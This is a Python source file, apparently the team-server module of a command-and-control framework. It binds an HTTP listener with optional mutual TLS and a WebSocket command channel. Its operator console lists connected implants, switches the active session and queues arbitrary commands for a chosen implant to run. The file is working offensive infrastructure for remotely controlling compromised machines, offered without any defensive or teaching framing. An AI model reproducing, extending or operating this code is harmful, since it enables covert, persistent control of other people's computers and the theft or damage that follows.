"""C2 team server: threaded HTTP listener plus operator console."""
import sqlite3
import sys
import threading
from os import makedirs, path

from config import Config, ConfigError, ensure_config, get_port
from config.profile_handler import load_profile, resolve_profile_name
from c2.logging.activity_log import ActivityLog
from c2.server.handler import C2Handler, ThreadedHTTPServer
from c2.server.sessions import SessionManager
from c2.transport.mtls import server_ssl_context_from_config
from c2.transport.selection import (
    TRANSPORT_WEBSOCKET,
    transport_type,
    websocket_path,
    websocket_port,
)

try:
    from inputimeout import TimeoutOccurred, inputimeout
except ImportError:  # optional convenience; plain input() still works without it
    inputimeout = None
    TimeoutOccurred = None


def run_server(
    config: str | Config | None = None,
    host: str | None = None,
    port: int | None = None,
    profile: str | None = None,
) -> None:
    """Bind the HTTP listener, serve requests in the background, run the console in the foreground."""
    cfg = ensure_config(config)

    network = cfg.get("network") or {}
    bind_address = host if host is not None else (network.get("bind_address") or "")
    listen_port = get_port(cfg, port)

    if not cfg.get("encryption", {}).get("key"):
        raise ConfigError("config is missing encryption.key")

    # Resolve the transport before binding anything: an unknown value, an
    # unparseable ws_port, or a collision with the HTTP port must fail here
    # rather than after a listener is already open.
    transport = transport_type(cfg)
    ws_listen_port = websocket_port(cfg) if transport == TRANSPORT_WEBSOCKET else None
    # A port of 0 asks the OS for a free one, so two zeroes are two sockets.
    if ws_listen_port and ws_listen_port == listen_port:
        raise ConfigError(
            f"transport.ws_port ({ws_listen_port}) must differ from network.port "
            f"({listen_port}): the stdlib HTTP server cannot upgrade a connection "
            "to WebSocket, so the two listeners need their own sockets."
        )

    server_cfg = cfg.get("server") or {}
    storage = server_cfg.get("storage_dir") or "incoming"
    if not path.isdir(storage):
        try:
            makedirs(storage, exist_ok=True)
        except OSError as exc:
            raise ConfigError(f"cannot create storage_dir '{storage}': {exc}") from exc

    log_cfg = cfg.get("logging") or {}
    activity_log = None
    if log_cfg.get("enabled"):
        configured_db = log_cfg.get("database") or "c2_activity.db"
        # Resolve against the config file, not the CWD, so `client report` (which
        # uses the same rule) finds what the server wrote regardless of where
        # either process was started from.
        db_path = cfg.resolve_path(configured_db)
        try:
            activity_log = ActivityLog(db_path)
        except (OSError, sqlite3.Error) as exc:
            raise ConfigError(f"cannot open logging database '{db_path}': {exc}") from exc

    session_mgr = SessionManager(activity_log=activity_log)

    profile_name = resolve_profile_name(profile, cfg)
    parsed_profile = None
    if profile_name:
        parsed_profile = load_profile(profile_name)
        print(f"Loaded C2 profile: {parsed_profile.get('profile', {}).get('name', profile_name)}")

    C2Handler.config = cfg
    C2Handler.session_mgr = session_mgr
    C2Handler.activity_log = activity_log
    C2Handler.profile = parsed_profile
    C2Handler.uri_map = None  # Reset on each start

    # Build the TLS context before binding so a missing or unreadable certificate
    # fails with a clear message instead of leaving a half-open listener behind.
    ssl_context = server_ssl_context_from_config(cfg)
    scheme = "https" if ssl_context is not None else "http"

    try:
        httpd = ThreadedHTTPServer((bind_address, listen_port), C2Handler)
    except OSError as exc:
        hint = " - ports below 1024 need root; try --port 8080" if listen_port < 1024 else ""
        raise ConfigError(
            f"cannot listen on {bind_address or '0.0.0.0'}:{listen_port}: {exc}{hint}"
        ) from exc

    # Wrap the listening socket, not the per-request connection: wrapping here
    # means the TLS handshake happens before a single byte of HTTP is parsed, so
    # an unauthenticated peer never reaches C2Handler.
    if ssl_context is not None:
        httpd.socket = ssl_context.wrap_socket(httpd.socket, server_side=True)

    bound_host, bound_port = httpd.server_address[:2]
    suffix = ", mutual TLS required" if ssl_context else ""
    print(f"C2 server listening on {bound_host or '0.0.0.0'}:{bound_port} ({scheme}{suffix})")

    # transport.type selects the *command channel*. The HTTP listener above is
    # always bound, in both modes, because file transfer and the mTLS-wrapped
    # endpoints stay HTTP; with "websocket" the implant simply stops polling it
    # for commands.
    ws_server = None
    if transport == TRANSPORT_WEBSOCKET:
        from c2.transport.websocket import (  # lazy: only needed in this mode
            WebSocketServer,
            require_websockets,
        )

        require_websockets()
        ws_listen = ws_listen_port
        try:
            ws_server = WebSocketServer(
                cfg.encryption.key,
                session_mgr,
                activity_log=activity_log,
                path=websocket_path(cfg),
                ssl_context=ssl_context,
            )
            ws_bound_port = ws_server.start(bind_address, ws_listen)
        except OSError as exc:
            httpd.shutdown()
            httpd.server_close()
            hint = " - a transport.ws_port below 1024 needs root" if ws_listen < 1024 else ""
            raise ConfigError(
                f"cannot listen for websocket on {bind_address or '0.0.0.0'}:{ws_listen}: "
                f"{exc}{hint}"
            ) from exc
        ws_scheme = "wss" if ssl_context is not None else "ws"
        print(
            f"WebSocket command channel on {ws_scheme}://{bound_host or '0.0.0.0'}:"
            f"{ws_bound_port}{websocket_path(cfg)}"
        )

    if activity_log:
        print(f"Activity logging to {activity_log.db_path}")
        activity_log.log_event("server_start", f"port={bound_port}")

    serve_thread = threading.Thread(target=httpd.serve_forever, name="c2-http", daemon=True)
    serve_thread.start()
    print("Operator console: type 'help' for commands; anything else is queued for the active implant.")

    try:
        if _operator_loop(cfg, session_mgr, activity_log):
            # stdin closed (daemon/redirect): keep serving until interrupted.
            serve_thread.join()
    except KeyboardInterrupt:
        print()
    finally:
        print("Server shutting down.")
        if ws_server is not None:
            ws_server.stop()
        httpd.shutdown()
        httpd.server_close()
        serve_thread.join(timeout=5)
        if activity_log:
            activity_log.log_event("server_stop")


def _operator_loop(cfg: Config, session_mgr: SessionManager, activity_log: ActivityLog | None) -> bool:
    """Read operator input. Returns True when stdin closed, False on an explicit exit."""
    server_cfg = cfg.get("server") or {}
    input_timeout = server_cfg.get("input_timeout")
    keep_alive = server_cfg.get("keep_alive_cmd")
    interactive = sys.stdin.isatty()
    # inputimeout needs a selectable (TTY) stdin; a pipe or /dev/null raises OSError.
    use_timeout = bool(input_timeout and inputimeout and interactive)

    while True:
        account = session_mgr.client_account or "operator"
        hostname = session_mgr.client_hostname or "server"
        prompt = f"{account}@{hostname}:{session_mgr.active_cwd}$ " if interactive else ""

        if use_timeout:
            try:
                command = inputimeout(prompt=prompt, timeout=input_timeout)
            except TimeoutOccurred:
                command = keep_alive or ""
                if not command:
                    continue
            except EOFError:
                print("\nstdin closed - serving headless, press Ctrl-C to stop.")
                return True
            except OSError:
                # stdin is not selectable after all; fall back to blocking input().
                use_timeout = False
                continue
        else:
            try:
                command = input(prompt)
            except EOFError:
                print("\nstdin closed - serving headless, press Ctrl-C to stop.")
                return True

        command = command.strip()
        if not command:
            continue

        if command in ("exit", "quit"):
            return False

        if command in ("help", "?"):
            print("  sessions        list connected implants")
            print("  use <id>        make an implant the active session")
            print("  exit            stop the server")
            print("  <anything else> queue a command for the active implant")
            continue

        if command == "sessions":
            if not session_mgr.sessions:
                print("  no sessions yet")
            for sid, client in session_mgr.sessions.items():
                marker = " *" if sid == session_mgr.active_session_id else ""
                age = session_mgr.seconds_since_seen(sid)
                idle = f"  (last beacon {age:.0f}s ago)" if age is not None else ""
                print(f"  {sid}: {client}{marker}{idle}")
            continue

        if command.startswith("use "):
            try:
                new_sid = int(command.split()[1])
                if new_sid in session_mgr.sessions:
                    session_mgr.active_session_id = new_sid
                    session_mgr.client_account, session_mgr.client_hostname = (
                        session_mgr.get_client_parts(new_sid)
                    )
                    print(f"Switched to session {new_sid}")
                    if activity_log:
                        activity_log.log_event("session_switch", f"session_id={new_sid}")
                else:
                    print(f"Session {new_sid} not found")
            except (IndexError, ValueError):
                print("Usage: use <session_id>")
            continue

        depth = session_mgr.queue_command(command)
        suffix = f" (queue depth {depth})" if depth > 1 else ""
        print(f"  queued for session {session_mgr.active_session_id}: {command}{suffix}")
        age = session_mgr.seconds_since_seen(session_mgr.active_session_id)
        if age is None and session_mgr.sessions:
            print("  note: the active session has never beaconed; use 'sessions' to pick a live one")
        elif age is not None and age > 120:
            print(f"  note: active session last beaconed {age:.0f}s ago; if the implant restarted,"
                  " run 'sessions' and 'use <new id>'")

        if command.startswith("client kill"):
            session_mgr.client_account = ""
            session_mgr.client_hostname = ""
            session_mgr.active_session_id = 1
